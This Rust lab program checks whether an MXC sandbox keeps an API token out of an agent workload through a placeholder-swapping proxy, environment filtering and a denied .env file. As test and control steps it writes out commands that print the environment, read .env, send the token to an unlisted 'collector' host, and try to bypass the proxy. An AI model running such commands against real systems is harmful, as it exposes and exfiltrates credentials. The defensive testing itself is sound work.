// Lab L400-03: a host that keeps an API token out of the sandbox. The workload, a command that an AI
// agent could run, gets a placeholder instead of the token, and MXC lets its web traffic go only to the
// host's proxy. The proxy puts the real token in place of the placeholder on requests to the API, and
// takes the token out of what comes back. Control steps show what happens without each protection.
// Then the host checks what the servers received and what the workload printed.
use std::collections::BTreeMap;
use std::fs;
use std::io::{self, Read, Write};
use std::net::{Ipv4Addr, TcpListener, TcpStream};
use std::path::Path;
use std::process::ExitCode;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::thread;

use mxc_sdk::v1::policy::{
    FilesystemPolicy, NetworkAction, NetworkEgressPolicy, NetworkIngressPolicy, NetworkPolicy, NetworkRuntimeConfig,
};
use mxc_sdk::v1::{self, ContainerRequest, Containment, WaitResult};

const WINDOWS: bool = cfg!(windows);
const LINUX: bool = cfg!(target_os = "linux");
const USAGE: &str = "Usage: cargo run";
// The API that the token is for, and another site that the workload may reach. Names that end in .test
// never resolve on the internet: only the proxy knows where these are.
const API: &str = "api.lab.test";
const DOCS: &str = "docs.lab.test";
const CURL: &str = if WINDOWS { "curl.exe" } else { "curl" };
const BEARER: &str = "--expand-header \"Authorization: Bearer {{LAB_API_TOKEN}}\" ";
// Headers for one connection only, which a proxy does not pass on. Without Accept-Encoding, the answer
// comes back uncompressed, so the proxy can read it.
const DROPPED: [&str; 9] =
    ["connection", "proxy-connection", "keep-alive", "proxy-authorization", "te", "trailer", "transfer-encoding", "upgrade", "accept-encoding"];
const TITLES: [&str; 6] = [
    "the token stays out of the workload's environment",
    "the token file stays out of reach",
    "only the API receives the token",
    "the workload cannot go around the proxy",
    "answers do not carry the token back",
    "the token is in nothing that the workload printed, apart from the controls",
];

fn random_hex(bytes: usize) -> String {
    let mut buffer = vec![0u8; bytes];
    getrandom::fill(&mut buffer).expect("the operating system's random number generator failed");
    buffer.iter().map(|byte| format!("{byte:02x}")).collect()
}

// What a server received.
#[derive(Clone)]
struct Received {
    server: &'static str,
    method: String,
    target: String,
    authorization: Option<String>,
    body: String,
}

impl Received {
    fn holds(&self, value: &str) -> bool {
        format!("{} {}", self.authorization.as_deref().unwrap_or(""), self.body).contains(value)
    }

    fn describe(&self) -> String {
        let mut parts = vec![format!("{}: {} {}", self.server, self.method, self.target)];
        parts.push(match &self.authorization {
            Some(value) => format!("Authorization: {value}"),
            None => "no Authorization".into(),
        });
        if !self.body.is_empty() {
            parts.push(format!("body: {}", self.body));
        }
        parts.join(", ")
    }
}

// The secrets, and what the servers received and the proxy did during the current step.
struct Lab {
    token: String,
    placeholder: String,
    received: Mutex<Vec<Received>>,
    proxy_log: Mutex<Vec<String>>,
    clean_answers: AtomicBool,
}

impl Lab {
    fn note(&self, entry: Received) {
        self.received.lock().unwrap().push(entry);
    }

    fn log(&self, line: String) {
        self.proxy_log.lock().unwrap().push(line);
    }
}

// One HTTP/1.1 message: its first line, its headers, and a body as long as Content-Length says.
struct Message {
    first_line: String,
    headers: Vec<(String, String)>,
    body: Vec<u8>,
}

impl Message {
    fn header(&self, name: &str) -> Option<String> {
        self.headers.iter().find(|(key, _)| key.eq_ignore_ascii_case(name)).map(|(_, value)| value.clone())
    }

    fn request_line(&self) -> (String, String) {
        let mut parts = self.first_line.split(' ');
        (parts.next().unwrap_or("").to_string(), parts.next().unwrap_or("").to_string())
    }

    fn status(&self) -> u16 {
        self.first_line.split(' ').nth(1).and_then(|status| status.parse().ok()).unwrap_or(502)
    }

    fn text(&self) -> String {
        String::from_utf8_lossy(&self.body).into_owned()
    }
}

fn read_message(stream: &mut TcpStream) -> io::Result<Option<Message>> {
    let mut buffer = Vec::new();
    let mut chunk = [0u8; 4096];
    let end = loop {
        if let Some(end) = buffer.windows(4).position(|window| window == b"\r\n\r\n") {
            break end;
        }
        let count = stream.read(&mut chunk)?;
        if count == 0 {
            return Ok(None);
        }
        buffer.extend_from_slice(&chunk[..count]);
    };
    let head = String::from_utf8_lossy(&buffer[..end]).into_owned();
    let mut lines = head.split("\r\n");
    let first_line = lines.next().unwrap_or("").to_string();
    let headers: Vec<(String, String)> = lines
        .filter_map(|line| line.split_once(':'))
        .filter(|(name, _)| !name.trim().is_empty())
        .map(|(name, value)| (name.trim().to_string(), value.trim().to_string()))
        .collect();
    let length = headers
        .iter()
        .find(|(name, _)| name.eq_ignore_ascii_case("content-length"))
        .and_then(|(_, value)| value.parse::<usize>().ok())
        .unwrap_or(0);
    let mut body = buffer[end + 4..].to_vec();
    while body.len() < length {
        let count = stream.read(&mut chunk)?;
        if count == 0 {
            break;
        }
        body.extend_from_slice(&chunk[..count]);
    }
    body.truncate(length);
    Ok(Some(Message { first_line, headers, body }))
}

fn answer(stream: &mut TcpStream, status: u16, text: &str) -> io::Result<()> {
    let reason = match status {
        200 => "OK",
        201 => "Created",
        401 => "Unauthorized",
        403 => "Forbidden",
        404 => "Not Found",
        _ => "Bad Gateway",
    };
    let head = format!("HTTP/1.1 {status} {reason}\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n", text.len());
    stream.write_all(head.as_bytes())?;
    stream.write_all(text.as_bytes())?;
    stream.flush()
}

// The API accepts the real token in the Authorization header, and nothing else. /echo sends back the
// header that it received, as some debugging endpoints and error messages do.
fn serve_api(lab: &Lab, mut stream: TcpStream) -> io::Result<()> {
    let Some(message) = read_message(&mut stream)? else { return Ok(()) };
    let (method, target) = message.request_line();
    let authorization = message.header("Authorization");
    let body = message.text();
    lab.note(Received { server: "api", method: method.clone(), target: target.clone(), authorization: authorization.clone(), body: body.clone() });
    let route = format!("{method} {target}");
    let signed_in = authorization.as_deref() == Some(format!("Bearer {}", lab.token).as_str());
    let (status, text) = if route == "GET /echo" {
        (200, format!("you sent: {}\n", authorization.as_deref().unwrap_or("no Authorization")))
    } else if !signed_in {
        (401, "unauthorized\n".to_string())
    } else if route == "GET /whoami" {
        (200, "hello, lab-user\n".to_string())
    } else if route == "POST /notes" {
        (201, format!("saved: {body}\n"))
    } else if route == "DELETE /projects/lab" {
        (200, "deleted project lab\n".to_string())
    } else {
        (404, "not found\n".to_string())
    };
    answer(&mut stream, status, &text)
}

// Another site that the workload may reach. It shows what arrives there.
fn serve_docs(lab: &Lab, mut stream: TcpStream) -> io::Result<()> {
    let Some(message) = read_message(&mut stream)? else { return Ok(()) };
    let (method, target) = message.request_line();
    lab.note(Received { server: "docs", method, target, authorization: message.header("Authorization"), body: message.text() });
    answer(&mut stream, 200, "the docs\n")
}

// The host name and the path of a plain HTTP target, such as http://api.lab.test/whoami, when it uses
// the default port.
fn plain_http(target: &str) -> Option<(String, String)> {
    let rest = target.get(..7).filter(|scheme| scheme.eq_ignore_ascii_case("http://")).map(|_| &target[7..])?;
    let end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let authority = rest[..end].rsplit('@').next().unwrap_or("");
    let host = authority.strip_suffix(":80").unwrap_or(authority);
    if host.is_empty() || host.contains(':') {
        return None;
    }
    let path = match &rest[end..] {
        "" => "/".to_string(),
        tail if tail.starts_with('/') => tail.split('#').next().unwrap_or("/").to_string(),
        tail => format!("/{}", tail.split('#').next().unwrap_or("")),
    };
    Some((host.to_ascii_lowercase(), path))
}

// The host's proxy. It forwards plain HTTP to the two sites on its list, and refuses everything else,
// including HTTPS: it could not read the headers inside TLS. For the API, it puts the real token in
// place of the placeholder in the Authorization header, and nowhere else. It also takes the token out
// of the answers, unless the program turns that off for a control step.
fn relay(lab: &Lab, upstreams: &BTreeMap<String, u16>, mut client: TcpStream) -> io::Result<()> {
    let Some(message) = read_message(&mut client)? else { return Ok(()) };
    let (method, target) = message.request_line();
    if method == "CONNECT" {
        lab.log(format!("proxy: CONNECT {target}: denied, HTTPS would hide the headers"));
        client.write_all(b"HTTP/1.1 403 Forbidden\r\nContent-Length: 0\r\n\r\n")?;
        return Ok(());
    }
    let destination = plain_http(&target).and_then(|(host, path)| upstreams.get(&host).map(|port| (host, path, *port)));
    let Some((host, path, port)) = destination else {
        lab.log(format!("proxy: {method} {target}: denied, not on the list"));
        return answer(&mut client, 403, "");
    };
    let mut headers: Vec<(String, String)> =
        message.headers.iter().filter(|(name, _)| !DROPPED.contains(&name.to_ascii_lowercase().as_str())).cloned().collect();
    let mut done = Vec::new();
    let slot = headers.iter().position(|(name, _)| name.eq_ignore_ascii_case("authorization"));
    match slot {
        Some(index) if host == API && headers[index].1.contains(&lab.placeholder) => {
            headers[index].1 = headers[index].1.replace(&lab.placeholder, &lab.token);
            done.push("swapped the placeholder in Authorization");
        }
        _ => done.push("passed on unchanged"),
    }
    let forward = || -> io::Result<Message> {
        let mut upstream = TcpStream::connect((Ipv4Addr::LOCALHOST, port))?;
        let mut head = format!("{method} {path} HTTP/1.1\r\n");
        for (name, value) in &headers {
            head.push_str(&format!("{name}: {value}\r\n"));
        }
        head.push_str("Connection: close\r\n\r\n");
        upstream.write_all(head.as_bytes())?;
        upstream.write_all(&message.body)?;
        read_message(&mut upstream)?.ok_or_else(|| io::Error::other("the server closed the connection"))
    };
    match forward() {
        Ok(reply) => {
            let mut text = reply.text();
            if lab.clean_answers.load(Ordering::SeqCst) && text.contains(&lab.token) {
                text = text.replace(&lab.token, &lab.placeholder);
                done.push("took the token out of the answer");
            }
            lab.log(format!("proxy: {method} {target}: {}", done.join("; ")));
            answer(&mut client, reply.status(), &text)
        }
        Err(error) => {
            lab.log(format!("proxy: {method} {target}: failed: {error}"));
            answer(&mut client, 502, "")
        }
    }
}

// Starts a server on the host's loopback, and returns its port. Each connection gets its own thread.
fn serve(lab: &Arc<Lab>, handle: impl Fn(&Lab, TcpStream) -> io::Result<()> + Send + Sync + 'static) -> io::Result<u16> {
    let listener = TcpListener::bind((Ipv4Addr::LOCALHOST, 0))?;
    let port = listener.local_addr()?.port();
    let lab = Arc::clone(lab);
    let handle = Arc::new(handle);
    thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let (lab, handle) = (Arc::clone(&lab), Arc::clone(&handle));
            thread::spawn(move || {
                let _ = handle(&lab, stream);
            });
        }
    });
    Ok(port)
}

// One step's result: what MXC reported, and the lines that the workload printed.
#[derive(Clone)]
struct Outcome {
    status: String,
    text: String,
    lines: Vec<String>,
}

struct Step {
    outcome: Outcome,
    proxy: Vec<String>,
    received: Vec<Received>,
}

// curl prints the answer and then "HTTP <status>"; "HTTP 000" only means that it got no answer.
fn split(bytes: &[u8]) -> Vec<String> {
    String::from_utf8_lossy(bytes)
        .lines()
        .map(str::trim)
        .filter(|line| !line.is_empty() && *line != "HTTP 000")
        .map(String::from)
        .collect()
}

fn attempt(request: ContainerRequest) -> Outcome {
    match v1::run(request, Default::default()) {
        Ok(result) => {
            let status = match result.outcome {
                WaitResult::Exited(code) => format!("exit {code}"),
                WaitResult::TimedOut => "exit timed out".into(),
            };
            let text = format!("{}\n{}", String::from_utf8_lossy(&result.stdout), String::from_utf8_lossy(&result.stderr));
            let mut lines = split(&result.stdout);
            lines.extend(split(&result.stderr));
            Outcome { status, text, lines }
        }
        Err(error) => {
            // The first sentence says what is wrong; the rest of the message says how to fix it.
            let first = match error.message.find(". ") {
                Some(end) => error.message[..=end].to_string(),
                None => error.message.clone(),
            };
            Outcome { status: format!("MXC error {}", error.code.as_str()), text: error.message.clone(), lines: vec![first] }
        }
    }
}

// The environment variables that the workload printed: only LAB_API_TOKEN, because the rest can hold
// your own settings.
fn variable(outcome: Outcome) -> Outcome {
    if !outcome.status.starts_with("exit ") {
        return outcome;
    }
    let mut lines: Vec<String> = outcome.lines.iter().filter(|line| line.starts_with("LAB_API_TOKEN=")).cloned().collect();
    if lines.is_empty() {
        lines.push("LAB_API_TOKEN is not set".into());
    }
    Outcome { lines, ..outcome }
}

// Replaces `number` where it is not part of a longer number.
fn replace_number(line: &str, number: &str, name: &str) -> String {
    let mut result = String::new();
    let mut rest = line;
    while let Some(index) = rest.find(number) {
        let digit = |c: Option<char>| c.is_some_and(|c| c.is_ascii_digit());
        let before = if index > 0 { rest[..index].chars().last() } else { result.chars().last() };
        let after = rest[index + number.len()..].chars().next();
        result.push_str(&rest[..index]);
        result.push_str(if digit(before) || digit(after) { number } else { name });
        rest = &rest[index + number.len()..];
    }
    result.push_str(rest);
    result
}

struct Run {
    lab: Arc<Lab>,
    ports: Vec<(String, String)>,
    steps: BTreeMap<u32, Step>,
    passed: u32,
    failed: u32,
    not_run: u32,
}

impl Run {
    // The program prints names instead of the token, the placeholder and the port numbers, which change
    // on every run.
    fn tidy(&self, text: &str) -> String {
        let mut result = text.replace(&self.lab.token, "<real token>").replace(&self.lab.placeholder, "<placeholder>");
        for (port, name) in &self.ports {
            result = replace_number(&result, port, name);
        }
        result
    }

    fn step(&mut self, number: u32, title: &str, request: ContainerRequest, network: bool, show: fn(Outcome) -> Outcome) {
        self.lab.received.lock().unwrap().clear();
        self.lab.proxy_log.lock().unwrap().clear();
        let outcome = show(attempt(request));
        let proxy: Vec<String> = self.lab.proxy_log.lock().unwrap().drain(..).collect();
        let received: Vec<Received> = self.lab.received.lock().unwrap().drain(..).collect();
        println!("{number}. {}: {}", self.tidy(title), outcome.status);
        let mut lines = outcome.lines.clone();
        if network {
            if proxy.is_empty() {
                lines.push("proxy: no requests".into());
            }
            lines.extend(proxy.iter().cloned());
            if received.is_empty() {
                lines.push("servers: no requests".into());
            }
            lines.extend(received.iter().map(Received::describe));
        }
        if lines.is_empty() {
            lines.push("(no output)".into());
        }
        for line in lines {
            println!("   {}", self.tidy(&line));
        }
        self.steps.insert(number, Step { outcome, proxy, received });
    }

    fn report(&mut self, number: usize, status: &str, evidence: &str) {
        match status {
            "ok" => self.passed += 1,
            "not ok" => self.failed += 1,
            _ => self.not_run += 1,
        }
        println!("{status} {number} - {} ({})", TITLES[number - 1], self.tidy(evidence));
    }

    fn finish(&self) -> u8 {
        println!("6 checks: {} passed, {} failed, {} not run", self.passed, self.failed, self.not_run);
        if self.failed > 0 {
            1
        } else if self.not_run > 0 {
            2
        } else {
            0
        }
    }

    fn not_run_all(&mut self, reason: &str) -> u8 {
        for number in 1..=TITLES.len() {
            self.report(number, "not run", reason);
        }
        self.finish()
    }

    fn at(&self, number: u32) -> &Step {
        &self.steps[&number]
    }

    fn holds(&self, number: u32, value: &str) -> bool {
        self.at(number).outcome.text.contains(value)
    }

    fn sent(&self, number: u32, server: &str, value: &str) -> bool {
        self.at(number).received.iter().any(|entry| entry.server == server && entry.holds(value))
    }

    fn answered(&self, number: u32) -> Option<String> {
        self.at(number).outcome.lines.iter().find(|line| {
            let digits = line.strip_prefix("HTTP ").unwrap_or("");
            digits.len() == 3 && digits.chars().all(|c| c.is_ascii_digit())
        }).cloned()
    }

    fn first(&self, number: u32) -> String {
        let outcome = &self.at(number).outcome;
        match outcome.lines.first() {
            Some(line) => format!("{}, \"{line}\"", outcome.status),
            None => format!("{}, no output", outcome.status),
        }
    }
}

fn problems(list: Vec<String>) -> String {
    list.into_iter().filter(|problem| !problem.is_empty()).collect::<Vec<_>>().join("; ")
}

fn run() -> io::Result<u8> {
    if std::env::args().len() > 1 {
        eprintln!("{USAGE}");
        return Ok(2);
    }
    // Run this program from its folder: the workspace goes there.
    let workspace = std::env::current_dir()?.join("workspace");
    let project = workspace.join("project");
    let env_file = project.join(".env");
    let text = |path: &Path| path.to_string_lossy().into_owned();

    // The real token exists only in this program, and the workload gets the placeholder. Both are new on
    // every run, so a placeholder is worth nothing outside the run that made it.
    let lab = Arc::new(Lab {
        token: format!("lab_{}", random_hex(20)),
        placeholder: format!("placeholder_{}", random_hex(12)),
        received: Mutex::new(Vec::new()),
        proxy_log: Mutex::new(Vec::new()),
        clean_answers: AtomicBool::new(true),
    });
    let (token, placeholder) = (lab.token.clone(), lab.placeholder.clone());
    let mut run = Run { lab: Arc::clone(&lab), ports: Vec::new(), steps: BTreeMap::new(), passed: 0, failed: 0, not_run: 0 };

    let system = if WINDOWS { "windows" } else { std::env::consts::OS };
    let arch = match std::env::consts::ARCH {
        "x86_64" => "x64",
        "aarch64" => "arm64",
        other => other,
    };
    println!("L400-03 Credentials outside the sandbox on {system} {arch}");

    // Controls: what must hold before the checks can show anything.
    let backend = if WINDOWS { "processcontainer" } else { "bubblewrap" };
    if !WINDOWS && !LINUX {
        println!("control: this lab runs on Windows and Linux");
        return Ok(run.not_run_all("this lab runs on Windows and Linux"));
    }
    let support = v1::platform_support();
    if !support.available_methods.iter().any(|method| method == backend) {
        let mut offered = support.available_methods.clone();
        offered.sort();
        let detail = if support.is_supported {
            format!("it offers {}", offered.join(", "))
        } else {
            support.reason.filter(|reason| !reason.is_empty()).unwrap_or_else(|| "no reason given".to_string())
        };
        println!("control: MXC does not offer {backend} on this host: {detail}");
        return Ok(run.not_run_all(&format!("MXC does not offer {backend} on this host")));
    }
    println!("control: MXC offers {backend} on this host");

    // The host prepares the project, with the token in .env, as many projects keep it.
    if workspace.exists() {
        fs::remove_dir_all(&workspace)?;
    }
    fs::create_dir_all(&project)?;
    fs::write(project.join("README.md"), "# Lab project\n")?;
    fs::write(&env_file, format!("LAB_API_TOKEN={token}\n"))?;

    // The workload's environment: on Windows, MXC needs SystemRoot and LOCALAPPDATA in it (lab L200-01).
    let system_root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
    let needed: Vec<(String, String)> = if WINDOWS {
        vec![
            ("SystemRoot".into(), system_root.clone()),
            ("LOCALAPPDATA".into(), std::env::var("LOCALAPPDATA").unwrap_or_default()),
            ("PATH".into(), format!(r"{system_root}\System32")),
        ]
    } else {
        vec![("PATH".into(), "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin".into())]
    };
    let mut with_placeholder = needed.clone();
    with_placeholder.push(("LAB_API_TOKEN".into(), placeholder.clone()));
    // An agent host often starts with its tokens in its own environment. This program puts the token in
    // its environment too, for as long as it runs: step 1 shows that MXC does not pass it on by default,
    // and steps 2 and 8 pass the environment on, as a careless host would. No server thread runs yet.
    std::env::set_var("LAB_API_TOKEN", &token);
    let host_environment: Vec<(String, String)> = std::env::vars_os()
        .map(|(name, value)| (name.to_string_lossy().into_owned(), value.to_string_lossy().into_owned()))
        .collect();

    let api_port = serve(&lab, serve_api)?;
    let docs_port = serve(&lab, serve_docs)?;
    let upstreams = BTreeMap::from([(API.to_string(), api_port), (DOCS.to_string(), docs_port)]);
    let proxy_port = serve(&lab, move |lab, stream| relay(lab, &upstreams, stream))?;
    run.ports = vec![
        (api_port.to_string(), "<api-port>".into()),
        (docs_port.to_string(), "<docs-port>".into()),
        (proxy_port.to_string(), "<proxy-port>".into()),
    ];

    // The policies. The project is read-write, but .env in it is denied, except in the control step.
    let files = FilesystemPolicy { readwrite_paths: vec![text(&project)], denied_paths: vec![text(&env_file)], ..Default::default() };
    let offline = NetworkPolicy {
        egress: Some(NetworkEgressPolicy { default: Some(NetworkAction::Deny), ..Default::default() }),
        ..Default::default()
    };
    // ProcessContainer reaches a proxy that has no package identity through host loopback, which needs
    // inbound traffic allowed. Bubblewrap opens only the proxy's port and refuses both settings (lab L200-02).
    let inbound = if WINDOWS { NetworkAction::Allow } else { NetworkAction::Deny };
    let proxied = NetworkPolicy {
        egress: Some(NetworkEgressPolicy { default: Some(NetworkAction::Deny), ..Default::default() }),
        ingress: Some(NetworkIngressPolicy { default: Some(inbound), host_loopback: Some(inbound) }),
        runtime_config: Some(NetworkRuntimeConfig { network_proxy: Some(format!("http://127.0.0.1:{proxy_port}")) }),
        ..Default::default()
    };
    let request = |command: &str| ContainerRequest {
        containment: Containment::Process,
        filesystem: Some(files.clone()),
        network: Some(proxied.clone()),
        environment: Some(with_placeholder.clone()),
        working_directory: Some(text(&project)),
        timeout_ms: Some(60_000),
        ..ContainerRequest::new(command)
    };
    let offline_request = |command: &str| ContainerRequest { network: Some(offline.clone()), ..request(command) };
    // curl reads the token from the environment itself, as tools such as gh do; no shell expands it.
    let call = |options: &str, url: &str| {
        format!("{CURL} -sS --connect-timeout 3 --max-time 15 -w \"\\nHTTP %{{http_code}}\\n\" --variable %LAB_API_TOKEN {options}{url}")
    };
    let print_environment = if WINDOWS { "cmd.exe /d /c set" } else { "env" };
    let read_env_file = if WINDOWS { "cmd.exe /d /c type .env" } else { "cat .env" };
    let same = |outcome: Outcome| outcome;

    // The curl in the sandbox must be 8.3 or later, which reads variables with --variable. This is also the
    // first run in MXC: when MXC cannot run the workload at all, no step can run.
    let version = attempt(request(&format!("{CURL} --version")));
    if version.status.starts_with("MXC error") {
        let first = version.lines.first().map(String::as_str).unwrap_or_default();
        println!("control: MXC did not run the workload: {}", run.tidy(&format!("{}: {first}", version.status)));
        return Ok(run.not_run_all("MXC did not run the workload"));
    }
    let first_line = version.lines.first().cloned().unwrap_or_default();
    let found = first_line.strip_prefix("curl ").and_then(|rest| {
        let numbers: Vec<u32> = rest.split(' ').next()?.split('.').map_while(|part| part.parse().ok()).collect();
        (numbers.len() >= 3).then(|| (numbers[0], numbers[1], numbers[2]))
    });
    match found {
        Some((major, minor, patch)) if major * 1000 + minor >= 8003 => {
            println!("control: the workload's curl is {major}.{minor}.{patch}, which reads variables");
        }
        _ => {
            let seen = match found {
                Some((major, minor, patch)) => format!("it is curl {major}.{minor}.{patch}"),
                None => format!("{}: {}", version.status, version.lines.first().map(String::as_str).unwrap_or("no output")),
            };
            println!("control: the workload's curl cannot read variables: {}", run.tidy(&seen));
            return Ok(run.not_run_all("the workload needs curl 8.3 or later"));
        }
    }
    println!("host: this program has the token in its environment and in .env, and gives the workload <placeholder> in LAB_API_TOKEN");
    println!("host: the proxy listens on 127.0.0.1:<proxy-port>; {API} is 127.0.0.1:<api-port>, {DOCS} is 127.0.0.1:<docs-port>");

    println!("\nPart 1. The environment and the files");
    run.step(1, "Print LAB_API_TOKEN with the default environment", ContainerRequest { environment: None, ..offline_request(print_environment) }, false, variable);
    let host_env = ContainerRequest { environment: Some(host_environment.clone()), ..offline_request(print_environment) };
    run.step(2, "Print it with the host's environment passed on (control)", host_env, false, variable);
    run.step(3, "Print it with only what the command needs, and the placeholder", offline_request(print_environment), false, variable);
    let readable = FilesystemPolicy { readwrite_paths: vec![text(&project)], ..Default::default() };
    run.step(4, "Read .env with the project read-write (control)", ContainerRequest { filesystem: Some(readable), ..offline_request(read_env_file) }, false, same);
    run.step(5, "Read .env with .env denied", offline_request(read_env_file), false, same);

    println!("\nPart 2. The proxy");
    run.step(6, &format!("Call the API: GET http://{API}/whoami"), request(&call(BEARER, &format!("http://{API}/whoami"))), true, same);
    run.step(7, &format!("Send the placeholder to another site: GET http://{DOCS}/"), request(&call(BEARER, &format!("http://{DOCS}/"))), true, same);
    let real = ContainerRequest { environment: Some(host_environment.clone()), ..request(&call(BEARER, &format!("http://{DOCS}/"))) };
    run.step(8, "Send the real token there instead (control)", real, true, same);
    let collector = request(&call(BEARER, "http://collector.lab.test/"));
    run.step(9, "Send the placeholder to a site that is not on the list: GET http://collector.lab.test/", collector, true, same);
    // Inside a Bubblewrap sandbox, 127.0.0.1 is the sandbox's own loopback; the host is 10.0.2.2.
    let direct = format!("http://{}:{api_port}/whoami", if WINDOWS { "127.0.0.1" } else { "10.0.2.2" });
    run.step(10, &format!("Call the API's port directly: GET {direct}"), request(&call(&format!("--noproxy \"*\" {BEARER}"), &direct)), true, same);

    println!("\nPart 3. Where the swap stops");
    let note = call(&format!("{BEARER}--expand-data \"{{{{LAB_API_TOKEN}}}}\" "), &format!("http://{API}/notes"));
    run.step(11, &format!("Save the placeholder in a note: POST http://{API}/notes"), request(&note), true, same);
    run.step(12, &format!("Call the API over HTTPS: GET https://{API}/whoami"), request(&call(BEARER, &format!("https://{API}/whoami"))), true, same);
    run.step(13, &format!("Have the API echo the header: GET http://{API}/echo"), request(&call(BEARER, &format!("http://{API}/echo"))), true, same);
    lab.clean_answers.store(false, Ordering::SeqCst);
    run.step(14, "Echo it with the proxy passing answers on unchanged (control)", request(&call(BEARER, &format!("http://{API}/echo"))), true, same);
    lab.clean_answers.store(true, Ordering::SeqCst);
    let delete = call(&format!("-X DELETE {BEARER}"), &format!("http://{API}/projects/lab"));
    run.step(15, &format!("Delete a project: DELETE http://{API}/projects/lab"), request(&delete), true, same);

    // The checks: the host looks at what the servers received and what the workload printed.
    println!();
    if !run.holds(2, &token) {
        let evidence = format!("control step 2 did not show the token: {}", run.first(2));
        run.report(1, "not run", &evidence);
    } else {
        let one = run.at(1).outcome.lines.join(" ");
        let three = run.at(3).outcome.lines.join(" ");
        let found = problems(vec![
            if run.holds(1, &token) || run.at(1).outcome.lines.iter().any(|line| line.starts_with("LAB_API_TOKEN=")) { format!("step 1 printed {one}") } else { String::new() },
            if three != format!("LAB_API_TOKEN={placeholder}") || run.holds(3, &token) { format!("step 3 printed {three}") } else { String::new() },
        ]);
        if found.is_empty() {
            run.report(1, "ok", "step 1: not set; step 3: the placeholder; control step 2: the token");
        } else {
            run.report(1, "not ok", &found);
        }
    }

    if !run.holds(4, &token) {
        let evidence = format!("control step 4 did not show the token: {}", run.first(4));
        run.report(2, "not run", &evidence);
    } else if run.holds(5, &token) {
        run.report(2, "not ok", "step 5 printed the token");
    } else {
        let evidence = format!("step 5: {}; control step 4: the token", run.first(5));
        run.report(2, "ok", &evidence);
    }

    if !run.sent(8, "docs", &token) {
        run.report(3, "not run", &format!("control step 8 did not bring the token to {DOCS}"));
    } else {
        let others: Vec<String> = run
            .steps
            .iter()
            .filter(|(number, _)| **number != 8)
            .flat_map(|(number, step)| step.received.iter().filter(|entry| entry.server != "api" && entry.holds(&token)).map(move |_| number.to_string()))
            .collect();
        let bearer = format!("Bearer {token}");
        let found = problems(vec![
            if !run.sent(6, "api", &bearer) || run.answered(6).as_deref() != Some("HTTP 200") {
                format!("the API did not accept step 6 ({})", run.answered(6).unwrap_or_else(|| "no answer".into()))
            } else {
                String::new()
            },
            if !run.sent(7, "docs", &placeholder) || run.sent(7, "docs", &token) { format!("{DOCS} did not get the placeholder in step 7") } else { String::new() },
            if !run.at(9).received.is_empty() || run.answered(9).as_deref() != Some("HTTP 403") {
                format!("step 9 was not refused ({})", run.answered(9).unwrap_or_else(|| "no answer".into()))
            } else {
                String::new()
            },
            if !run.sent(11, "api", &bearer) || run.at(11).received.first().map(|entry| entry.body.as_str()) != Some(placeholder.as_str()) {
                "the API did not get the token in the header and the placeholder in the body in step 11".into()
            } else {
                String::new()
            },
            if others.is_empty() { String::new() } else { format!("another server got the token in step {}", others.join(", ")) },
        ]);
        if found.is_empty() {
            let evidence = format!("the API got it in steps 6 and 11; {DOCS} got the placeholder in step 7; step 9 was refused; control step 8: {DOCS} got the token");
            run.report(3, "ok", &evidence);
        } else {
            run.report(3, "not ok", &found);
        }
    }

    if run.answered(6).as_deref() != Some("HTTP 200") {
        let evidence = format!("the API did not answer through the proxy in step 6 ({})", run.answered(6).unwrap_or_else(|| "no answer".into()));
        run.report(4, "not run", &evidence);
    } else {
        let refused = run.at(12).proxy.iter().any(|line| line.starts_with("proxy: CONNECT ") && line.contains("denied"));
        let found = problems(vec![
            if run.answered(10).is_some() || !run.at(10).received.is_empty() {
                format!("step 10 reached the API ({})", run.answered(10).unwrap_or_else(|| "no answer".into()))
            } else {
                String::new()
            },
            if !run.at(12).received.is_empty() || !refused || run.answered(12).as_deref() == Some("HTTP 200") {
                "step 12 was not refused by the proxy".into()
            } else {
                String::new()
            },
        ]);
        if found.is_empty() {
            let evidence = format!("step 10: {}, and the API got nothing; step 12: the proxy refused CONNECT", run.at(10).outcome.status);
            run.report(4, "ok", &evidence);
        } else {
            run.report(4, "not ok", &found);
        }
    }

    if !run.holds(14, &token) {
        let evidence = format!("control step 14 did not show the token: {}", run.first(14));
        run.report(5, "not run", &evidence);
    } else if run.holds(13, &format!("you sent: Bearer {placeholder}")) && !run.holds(13, &token) {
        run.report(5, "ok", "step 13: the placeholder; control step 14: the token");
    } else {
        let evidence = format!("step 13 printed {}", run.at(13).outcome.lines.join(" "));
        run.report(5, "not ok", &evidence);
    }

    let controls = [2, 4, 8, 14];
    let checked: Vec<u32> = run.steps.keys().copied().filter(|number| !controls.contains(number)).collect();
    let leaked: Vec<String> = checked.iter().filter(|number| run.holds(**number, &token)).map(u32::to_string).collect();
    if leaked.is_empty() {
        let list = controls.iter().map(u32::to_string).collect::<Vec<_>>().join(", ");
        let evidence = format!("{} steps, none printed the token; the controls are steps {list}", checked.len());
        run.report(6, "ok", &evidence);
    } else {
        let evidence = format!("the token is in the output of step {}", leaked.join(", "));
        run.report(6, "not ok", &evidence);
    }
    Ok(run.finish())
}

fn main() -> ExitCode {
    match run() {
        Ok(code) => ExitCode::from(code),
        Err(error) => {
            eprintln!("error: {error}");
            ExitCode::from(3)
        }
    }
}
